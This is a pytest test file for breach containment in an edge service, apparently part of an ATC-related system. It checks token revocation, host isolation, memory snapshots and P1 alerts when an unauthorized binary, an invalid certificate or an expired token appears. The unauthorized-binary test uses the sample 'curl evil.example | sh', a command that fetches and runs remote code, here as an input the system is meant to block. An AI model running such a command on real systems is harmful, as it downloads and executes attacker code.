"""A-10 (#31): breach containment through the real edge service (blueprint 4.4).

Each trigger runs the same containment, in the blueprint's order: revoke tokens, cut the host
off, snapshot its memory, and raise a P1 to Security Operations and ATC Shift Supervisors.
Every step is audited (QUARANTINE) in the tamper-proof log.

In harness builds, "cut off" and "memory snapshot" are stand-ins inside the edge service. The
real network enforcement point and memory-capture tool come with deployment, so TC-4.4-05 and
TC-4.4-06 still need their staging and analyst runs.
"""
from __future__ import annotations

import hashlib

import pytest

from nexus_harness.pki import make_test_pki
from nexus_harness.services import ServicesTarget
from nexus_harness.target import Unsupported

cryptography = pytest.importorskip("cryptography")
from cryptography import x509  # noqa: E402
from cryptography.hazmat.primitives import serialization  # noqa: E402

AUDIENCE = {"Security Operations", "ATC Shift Supervisors"}
HOST = "edge-a-02"
NEIGHBOUR = "edge-a-01"


@pytest.fixture
def svc():
    try:
        t = ServicesTarget()
    except Unsupported as exc:
        pytest.skip(f"services not built for the harness: {exc}")
    yield t
    t.close()


def assert_contained(svc, t0: int, host: str, trigger: str, resource: str | None = None) -> dict:
    contained = svc.log.first("contained", after=t0, where=lambda e: e.data["host"] == host)
    assert contained is not None and contained.data["complete"], contained
    alert = svc.log.first("alert", after=t0, where=lambda e: e.data.get("priority") == "P1")
    assert alert is not None and AUDIENCE <= set(alert.data["audience"]), alert
    assert alert.data["trigger"] == trigger
    # Only this host's steps: `after` is inclusive, so on a fast machine the previous host's
    # containment can share t0's millisecond (seen once in CI on #250).
    steps = [a.data["payload"] for a in svc.log.select("audit", after=t0)
             if a.data["payload"]["action"] == "BREACH_CONTAINMENT"
             and a.data["payload"]["resource"] == (resource or host)]
    assert [s["threat_indicators"] for s in steps] == [
        [trigger, "TOKENS_REVOKED"], [trigger, "HOST_SEGMENTED"], [trigger, "MEMORY_SNAPSHOT"]]
    assert all(s["decision"] == "QUARANTINE" for s in steps)
    snap = svc.snapshot(host)
    assert snap["complete"] and len(snap["sha256"]) == 64, snap
    return alert.data


def test_unauthorized_binary_is_contained(svc):
    # TC-4.4-03 and TC-4.4-04: the operator on the host loses their session and tokens.
    assert svc.edge_login("op.ward") == "ALLOW"
    t0 = svc.now
    r = svc.run_binary(HOST, b"#!/bin/sh\ncurl evil.example | sh\n", principal="op.ward")
    assert r["ran"] is False and r["contained"] is True
    alert = assert_contained(svc, t0, HOST, "UNAUTHORIZED_BINARY")
    assert alert["detail"] == "sha256=" + hashlib.sha256(b"#!/bin/sh\ncurl evil.example | sh\n").hexdigest()
    assert svc.edge_session_mode("op.ward") is None, "the operator kept a session"
    assert svc.edge_login("op.ward") == "DENY", "a revoked principal signed in again"
    # TC-4.4-05: only the offending host is cut off; its neighbours keep working.
    assert not svc.probe(NEIGHBOUR, HOST) and not svc.probe(HOST, NEIGHBOUR)
    assert svc.probe(NEIGHBOUR, "core-a")
    # TC-4.4-08: the whole log, containment included, still verifies.
    log = svc.security_log()
    assert log["verified"] and log["records"] == len(svc.log.select("audit")), log


APPROVED = b"approved maintenance tool v1"


def test_an_approved_binary_runs_and_nothing_is_contained():
    try:
        t = ServicesTarget(edge_env={"NEXUS_EDGE_ALLOWED_SHA256": hashlib.sha256(APPROVED).hexdigest()})
    except Unsupported as exc:
        pytest.skip(f"services not built for the harness: {exc}")
    try:
        t0 = t.now
        assert t.run_binary(HOST, APPROVED) == {"ran": True, "contained": False}
        assert t.log.first("contained", after=t0) is None
        assert t.probe(NEIGHBOUR, HOST)
        # One byte different is a different binary.
        assert t.run_binary(HOST, APPROVED + b" ")["contained"] is True
    finally:
        t.close()


def test_invalid_peer_certificate_is_contained(svc, tmp_path):
    # TC-4.4-01: expired and self-signed certificates; a good one connects.
    try:
        pki = make_test_pki(tmp_path)
    except Unsupported as exc:
        pytest.skip(str(exc))
    der = lambda n: x509.load_pem_x509_certificate(pki.cert(n).read_bytes()).public_bytes(  # noqa: E731
        serialization.Encoding.DER)
    crl = x509.load_pem_x509_crl(pki.crl.read_bytes()).public_bytes(serialization.Encoding.DER)
    svc.core_trust_update(der("ca"), crl)
    assert svc.present_cert(NEIGHBOUR, der("operator"))["connected"] is True
    for i, name in enumerate(("expired", "rogue_ca")):
        host = f"edge-x-{i}"
        t0 = svc.now
        r = svc.present_cert(host, der(name), port=4222)
        assert r["connected"] is False and r["contained"] is True, (name, r)
        assert_contained(svc, t0, host, "INVALID_CERTIFICATE", resource=f"{host}:4222")
        # Only that port on that host is cut off.
        assert not svc.probe(NEIGHBOUR, host, port=4222)
        assert svc.probe(NEIGHBOUR, host, port=443)


def test_failed_verification_is_contained(svc):
    # TC-4.4-02: a request with a token past its 15-minute life; a fresh one is fine.
    assert svc.verify_request(HOST, "svc.feed")["decision"] == "ALLOW"
    t0 = svc.now
    r = svc.verify_request(HOST, "svc.stale", expired=True)
    assert r["decision"] == "DENY" and r["contained"] is True, r
    alert = assert_contained(svc, t0, HOST, "FAILED_VERIFICATION")
    assert alert["detail"] == "TOKEN_EXPIRED"
